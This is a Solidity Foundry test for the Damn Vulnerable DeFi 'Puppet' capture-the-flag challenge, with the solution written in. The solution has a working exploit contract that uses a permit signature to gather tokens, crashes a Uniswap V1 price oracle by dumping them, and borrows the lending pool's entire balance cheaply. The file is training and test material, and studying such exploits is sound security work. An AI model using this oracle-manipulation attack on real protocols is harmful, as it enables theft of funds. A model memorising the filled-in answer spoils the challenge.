// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {PuppetPool} from "../../src/puppet/PuppetPool.sol";
import {IUniswapV1Exchange} from "../../src/puppet/IUniswapV1Exchange.sol";
import {IUniswapV1Factory} from "../../src/puppet/IUniswapV1Factory.sol";

contract PuppetChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPrivateKey;

    uint256 constant UNISWAP_INITIAL_TOKEN_RESERVE = 10e18;
    uint256 constant UNISWAP_INITIAL_ETH_RESERVE = 10e18;
    uint256 constant PLAYER_INITIAL_TOKEN_BALANCE = 1000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 25e18;
    uint256 constant POOL_INITIAL_TOKEN_BALANCE = 100_000e18;

    DamnValuableToken token;
    PuppetPool lendingPool;
    IUniswapV1Exchange uniswapV1Exchange;
    IUniswapV1Factory uniswapV1Factory;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPrivateKey) = makeAddrAndKey("player");

        startHoax(deployer);

        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deploy a exchange that will be used as the factory template
        IUniswapV1Exchange uniswapV1ExchangeTemplate =
            IUniswapV1Exchange(deployCode(string.concat(vm.projectRoot(), "/builds/uniswap/UniswapV1Exchange.json")));

        // Deploy factory, initializing it with the address of the template exchange
        uniswapV1Factory = IUniswapV1Factory(deployCode("builds/uniswap/UniswapV1Factory.json"));
        uniswapV1Factory.initializeFactory(address(uniswapV1ExchangeTemplate));

        // Deploy token to be traded in Uniswap V1
        token = new DamnValuableToken();

        // Create a new exchange for the token
        uniswapV1Exchange = IUniswapV1Exchange(uniswapV1Factory.createExchange(address(token)));

        // Deploy the lending pool
        lendingPool = new PuppetPool(address(token), address(uniswapV1Exchange));

        // Add initial token and ETH liquidity to the pool
        token.approve(address(uniswapV1Exchange), UNISWAP_INITIAL_TOKEN_RESERVE);
        uniswapV1Exchange.addLiquidity{value: UNISWAP_INITIAL_ETH_RESERVE}(
            0, // min_liquidity
            UNISWAP_INITIAL_TOKEN_RESERVE,
            block.timestamp * 2 // deadline
        );

        token.transfer(player, PLAYER_INITIAL_TOKEN_BALANCE);
        token.transfer(address(lendingPool), POOL_INITIAL_TOKEN_BALANCE);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(uniswapV1Exchange.factoryAddress(), address(uniswapV1Factory));
        assertEq(uniswapV1Exchange.tokenAddress(), address(token));
        assertEq(
            uniswapV1Exchange.getTokenToEthInputPrice(1e18),
            _calculateTokenToEthInputPrice(1e18, UNISWAP_INITIAL_TOKEN_RESERVE, UNISWAP_INITIAL_ETH_RESERVE)
        );
        assertEq(lendingPool.calculateDepositRequired(1e18), 2e18);
        assertEq(lendingPool.calculateDepositRequired(POOL_INITIAL_TOKEN_BALANCE), POOL_INITIAL_TOKEN_BALANCE * 2);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_puppet() public checkSolvedByPlayer {
        // ---- 1. Build the EIP-712 permit signature off-chain (no tx, just signing) ----
        uint256 deadline = block.timestamp + 1 hours;

        bytes32 PERMIT_TYPEHASH =
            keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");

        // Precompute the attacker contract's future address (player's next CREATE address)
        address attacker = vm.computeCreateAddress(player, vm.getNonce(player));

        bytes32 structHash = keccak256(
            abi.encode(
                PERMIT_TYPEHASH,
                player,
                attacker,
                PLAYER_INITIAL_TOKEN_BALANCE,
                token.nonces(player), // solmate ERC20Permit nonce, starts at 0
                deadline
            )
        );

        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", token.DOMAIN_SEPARATOR(), structHash));

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPrivateKey, digest);

        // ---- 2. Single transaction: deploy attacker contract, which does everything ----
        new PuppetAttacker{value: PLAYER_INITIAL_ETH_BALANCE}(
            address(token),
            address(uniswapV1Exchange),
            address(lendingPool),
            recovery,
            PLAYER_INITIAL_TOKEN_BALANCE,
            deadline,
            v,
            r,
            s
        );
    }

    // Utility function to calculate Uniswap prices
    function _calculateTokenToEthInputPrice(uint256 tokensSold, uint256 tokensInReserve, uint256 etherInReserve)
        private
        pure
        returns (uint256)
    {
        return (tokensSold * 997 * etherInReserve) / (tokensInReserve * 1000 + tokensSold * 997);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player executed a single transaction
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");

        // All tokens of the lending pool were deposited into the recovery account
        assertEq(token.balanceOf(address(lendingPool)), 0, "Pool still has tokens");
        assertGe(token.balanceOf(recovery), POOL_INITIAL_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }
}

contract PuppetAttacker {
    constructor(
        address _token,
        address _exchange,
        address _lendingPool,
        address _recovery,
        uint256 _tokenAmount,
        uint256 _deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) payable {
        DamnValuableToken token = DamnValuableToken(_token);
        IUniswapV1Exchange exchange = IUniswapV1Exchange(_exchange);
        PuppetPool lendingPool = PuppetPool(_lendingPool);
        address player = tx.origin; // player is the EOA that triggered this deployment

        // 3. Use the signature to approve this contract, then pull player's DVT
        token.permit(player, address(this), _tokenAmount, _deadline, v, r, s);
        token.transferFrom(player, address(this), _tokenAmount);

        // 4. Dump all DVT into Uniswap, crashing the DVT/ETH price
        token.approve(_exchange, _tokenAmount);
        exchange.tokenToEthSwapInput(_tokenAmount, 1, _deadline);

        // 5. Now borrowing is dirt cheap — borrow the pool's entire DVT balance
        uint256 poolBalance = token.balanceOf(_lendingPool);
        uint256 depositRequired = lendingPool.calculateDepositRequired(poolBalance);

        lendingPool.borrow{value: depositRequired}(poolBalance, _recovery);

        // 6. Return any leftover ETH to the player (optional cleanup)
        if (address(this).balance > 0) {
            payable(player).transfer(address(this).balance);
        }
    }
}
